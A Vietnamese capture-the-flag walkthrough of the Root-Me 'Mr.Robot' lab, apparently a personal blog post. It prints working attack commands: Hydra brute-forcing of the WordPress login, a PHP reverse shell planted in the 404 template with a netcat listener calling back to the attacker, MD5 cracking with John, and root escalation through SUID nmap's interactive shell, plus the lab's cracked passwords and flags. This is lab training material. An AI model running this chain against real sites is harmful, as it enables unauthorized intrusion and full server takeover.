---
title: "Lab 01: Mr.Robot"
date: 2026-11-28
draft: false
description: "Mr.Robot1"
tags: ["Root-me", "Pentest", "Offensive"]
---

## Giới thiệu
Lab Mr-Robot (bản gốc là máy ảo "Mr-Robot: 1" trên VulnHub, lấy cảm hứng từ series phim cùng tên) có mục tiêu là tìm 3 key (flag) ẩn trên máy mục tiêu: key-1-of-3, key-2-of-3 và key-3-of-3. Mỗi key ứng với một mức độ khó tăng dần:

- Key 1: nằm ở tầng thu thập thông tin, thường tìm thấy khi khám phá dịch vụ web của máy.
- Key 2: yêu cầu bạn giành được quyền truy cập vào hệ thống (đạt shell ở mức người dùng thường) rồi tìm key trong khu vực của user đó.
- Key 3: yêu cầu leo thang đặc quyền lên root để đọc key cuối cùng.

## Information Gathering
Sử dụng nmap để tìm kiếm những cổng và dịch vụ mở
```
sudo nmap -sV -sC  ctf05.root-me.org
```
| Tùy chọn| Giải thích|
|--|--|
| -sV| nhận diện phiên bản dịch vụ|
| -sC| chạy script mặc định (NSE default scripts)|

![alt text](images/image.png)
Truy cập vào web http://ctf05.root-me.org
![alt text](images/image-1.png)
Chỉ là một trang web cho phép chúng ta nhập những câu lệnh, nhưng không có gì khả nghi.

Sử dụng công cụ FFUF để tìm kiếm các đường dẫn, thư mục ẩn trên website
```
ffuf -u http://ctf05.root-me.org/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403
```
Kết quả thu được những thư mục ẩn khả nghi sau:
```
admin, login,readme,robot.txt,robots,wp-admin,wp-login,...
```
Thử đường dẫn robots.txt nhận được kết quả sau
![alt text](images/image-2.png)
Điều hướng tới key1-of-3.txt, đây là flag đầu tiên thu được.
![alt text](images/image-3.png)
Download file dic kia về bằng wget và kiểm tra
```
wget http://ctf05.root-me.org/fsocity.dic
``` 
![alt text](images/image-4.png)
Đọc nội dung 20 dòng đầu tiên
```
┌──(kali㉿kali)-[~]
└─$ head -n 20 fsocity.dic 
true
false
wikia
from
the
now
Wikia
extensions
scss
window
http
var
page
Robot
Elliot
styles
and
document
mrrobot
com
```
Đây có vẻ là một file từ điển dùng để brute force một endpoint đăng nhập, tiếp tục truy cập vào endpoint /login
![alt text](images/image-6.png)
Một trang đăng nhập wordpress hiện ra,thử đăng nhập bằng tài khoản mặc định admin/admin 
![alt text](images/image-7.png)
Thông báo lỗi trả về đã tiết lộ manh mối quan trọng, website đã thông báo cho chúng ta rằng người dùng admin không tồn tại, hướng đi tiếp theo là cần tìm kiếm một user thực sự tồn tại trong hệ thống này.

## Initial Access
Để tìm kiếm một username tồn tại trong hệ thống, chúng ta sẽ tiến hành Brute Force form đăng nhập WP, đây là lúc sử dụng lại file từ điển ở robots.txt. Nhưng trước hết cần loại bỏ những từ trùng lặp trong file.
```
sort -u fsocity.dic > payload.txt
```
Sử dụng Burp Suite bắt request khi gửi thông tin đăng nhập thu được form như sau
```
log=admin&pwd=admin&wp-submit=Log+In&redirect_to=https%3A%2F%2Fctf05.root-me.org%2Fwp-admin%2F&testcookie=1
```
Bắt đầu dùng Hydra để Brute Force tên đăng nhập.
```
hydra -L payload.txt -p invalidpass ctf05.root-me.org http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:Invalid username" -V
```
Đợi một lúc chúng ta sẽ tìm được một username tên elliot. Sau khi biết được có user tên elliot, chúng ta sẽ tiếp tục Brute Force form đăng nhập wordpress để tìm password, nhưng lần này sử dụng username là elliot.
```
hydra -vV -l elliot -P robots.txt ctf05.root-me.org http-post-form '/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:F=is incorrect'
```
Kết quả thu được password của người dùng elliot là ER28-0652.
Tiến hành đăng nhập vào website ban đầu
![alt text](images/image-8.png)
Giờ là lúc tìm cách để RCE web server này bằng cách chèn shell độc hại. Mở một tab kali và lắng nghe sẵn trên cổng 5000
```
nc -lnvp 5000
```
Trong mục Appearance => Editor, để ý thấy có đường dẫn 404.php, đây là một vị trí tuyệt vời để chèn shell độc hại vì ta có thể trigger nó bất cứ lúc nào bằng cách gọi URL độc hại.
![alt text](images/image-10.png)
Chọn vào 404 Template ở sidebar bên phải và thay toàn bộ nội dung file bằng PHP reverse shell có sẵn trong kali.
```
cat /usr/share/webshells/php/php-reverse-shell.php
```
> Lưu ý: Sửa 2 dòng quan trọng ở đầu file là IP và Port của máy mình.

Sau khi upload xong theme, truy cập vào 1 đường dẫn không tồn tại để trigger shell. Ví dụ http://ctf07.root-me.org/wp-content/themes/twentyfifteen/404.php

> Lưu ý: Vì Root-Me không có VPN mà kali của chúng ta đang ở trong LAN nội bộ nên muốn nhận reverse shell phải NAT PORT cần gọi về trên Router nhà, ở đây mình sẽ NAT PORT 5000 trên modem Draytek.

![alt text](images/image-11.png)
Trên Kali đã nhận được reverse shell
![alt text](images/image-12.png)
Sau khi có shell trên máy chủ, dùng python để ổn định shell
```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
Xem mình đang đăng nhập với tư cách người dùng gì 
![alt text](images/image-13.png)
Liệt kê các thư mục có sẵn trên máy, chúng ta tìm thấy thư mục /home/robot.
```
daemon@linux:/home$ ls
ls
robot
daemon@linux:/home$ cd robot
cd robot
daemon@linux:/home/robot$ ls
ls
key-2-of-3.txt	password.raw-md5
```
Dùng cat để đọc file key kia nhưng tài khoản của chúng ta không có quyền
```
daemon@linux:/home/robot$ cat key-2-of-3.txt
cat key-2-of-3.txt
cat: key-2-of-3.txt: Permission denied
daemon@linux:/home/robot$ 
```
Tuy nhiên file thứ 2 lại đọc được
```
cat password.raw-md5
robot:c3fcd3d76192e4007dfb496cca67e13b
```
## Lateral Movement
Đây là một mật khẩu băm MD5 không có salt, chúng ta sẽ dùng John The Ripper để crack mật khẩu này
```
──(kali㉿kali)-[~]
└─$ echo 'c3fcd3d76192e4007dfb496cca67e13b' > hash.txt
                                                                                                                                                                                              
┌──(kali㉿kali)-[~]
└─$ john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
Created directory: /home/kali/.john
Using default input encoding: UTF-8
Loaded 1 password hash (Raw-MD5 [MD5 256/256 AVX2 8x3])
Warning: no OpenMP support for this hash type, consider --fork=4
Press 'q' or Ctrl-C to abort, almost any other key for status
abcdefghijklmnopqrstuvwxyz (?)     
1g 0:00:00:00 DONE (2026-11-28 23:57) 100.0g/s 4070Kp/s 4070Kc/s 4070KC/s bonjour1..teletubbies
Use the "--show --format=Raw-MD5" options to display all of the cracked passwords reliably
Session completed. 
```
Kết quả thu được mật khẩu của user robot là: abcdefghijklmnopqrstuvwxyz

Tiếp đó đăng nhập máy chủ bằng tài khoản robot và có được key thứ 2
```
daemon@linux:/home/robot$ su robot
su robot
Password: abcdefghijklmnopqrstuvwxyz

robot@linux:~$ pwd
pwd
/home/robot
robot@linux:~$ cat key-2-of-3.txt
cat key-2-of-3.txt
Congratz! You got the second key. Try to get the last one ;)
robot@linux:~$ 
```
## Privilege Escalation
Đầu tiên xem người dùng robot có được chạy lệnh nào với quyền root mà không cần password không nhưng không thu thập được gì.
```
robot@linux:~$ sudo -l
sudo -l
[sudo] password for robot: abcdefghijklmnopqrstuvwxyz

Sorry, user robot may not run sudo on linux.
robot@linux:~$ 
```
Vector tiếp theo là tìm SUID Binaries
```
robot@linux:~$ find / -perm -4000 -type f 2>/dev/null
find / -perm -4000 -type f 2>/dev/null
/bin/ping
/bin/umount
/bin/mount
/bin/ping6
/bin/su
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/sudo
/usr/local/bin/nmap
/usr/lib/openssh/ssh-keysign
/usr/lib/eject/dmcrypt-get-device
/usr/lib/vmware-tools/bin32/vmware-user-suid-wrapper
/usr/lib/vmware-tools/bin64/vmware-user-suid-wrapper
/usr/lib/pt_chown
robot@linux:~$ 
```
/usr/local/bin/nmap có SUID bit,tệp thực thi này thuộc sở hữu của người dùng root. Vì bit SUID của nó đã được thiết lập, điều đó có nghĩa là về mặt lý thuyết, nmap có thể thực thi các lệnh với quyền root.
Sử dụng nmap --help để xem các tùy chọn
```
robot@linux:~$ nmap --help
nmap --help
Nmap 3.81 Usage: nmap [Scan Type(s)] [Options] <host or net list>
Some Common Scan Types ('*' options require root privileges)
* -sS TCP SYN stealth port scan (default if privileged (root))
  -sT TCP connect() port scan (default for unprivileged users)
* -sU UDP port scan
  -sP ping scan (Find any reachable machines)
* -sF,-sX,-sN Stealth FIN, Xmas, or Null scan (experts only)
  -sV Version scan probes open ports determining service & app names/versions
  -sR RPC scan (use with other scan types)
Some Common Options (none are required, most can be combined):
* -O Use TCP/IP fingerprinting to guess remote operating system
  -p <range> ports to scan.  Example range: 1-1024,1080,6666,31337
  -F Only scans ports listed in nmap-services
  -v Verbose. Its use is recommended.  Use twice for greater effect.
  -P0 Don't ping hosts (needed to scan www.microsoft.com and others)
* -Ddecoy_host1,decoy2[,...] Hide scan using many decoys
  -6 scans via IPv6 rather than IPv4
  -T <Paranoid|Sneaky|Polite|Normal|Aggressive|Insane> General timing policy
  -n/-R Never do DNS resolution/Always resolve [default: sometimes resolve]
  -oN/-oX/-oG <logfile> Output normal/XML/grepable scan logs to <logfile>
  -iL <inputfile> Get targets from file; Use '-' for stdin
* -S <your_IP>/-e <devicename> Specify source address or network interface
  --interactive Go into interactive mode (then press h for help)
Example: nmap -v -sS -O www.my.com 192.168.0.0/16 '192.88-90.*.*'
SEE THE MAN PAGE FOR MANY MORE OPTIONS, DESCRIPTIONS, AND EXAMPLES 
```
--interactive là một tùy chọn cho phép thực thi lệnh trên hệ thống.
```
robot@linux:~$ nmap --interactive
nmap --interactive

Starting nmap V. 3.81 ( http://www.insecure.org/nmap/ )
Welcome to Interactive Mode -- press h <enter> for help
nmap> 
```
Sau khi vào được giao diện interactive chạy !sh. Vì nmap có quyền SUID (chạy với quyền owner của file) lệnh !sh sẽ spawn ra một shell mang quyền root.
```
nmap> !sh
!sh
# whoami
whoami
root
# id
id
uid=1002(robot) gid=1002(robot) euid=0(root) groups=0(root),1002(robot)
# 
```
Search Key cuối cùng
```
find / -iname "key-3*" 2>/dev/null
```
Cuối cùng tìm được key cuối cùng
```
# find / -iname "key-3*" 2>/dev/null
find / -iname "key-3*" 2>/dev/null
/root/key-3-of-3.txt
# cat /root/key-3-of-3.txt
cat /root/key-3-of-3.txt
ff503ad178dcf90bb94bbd23fc9f1dae
# 
```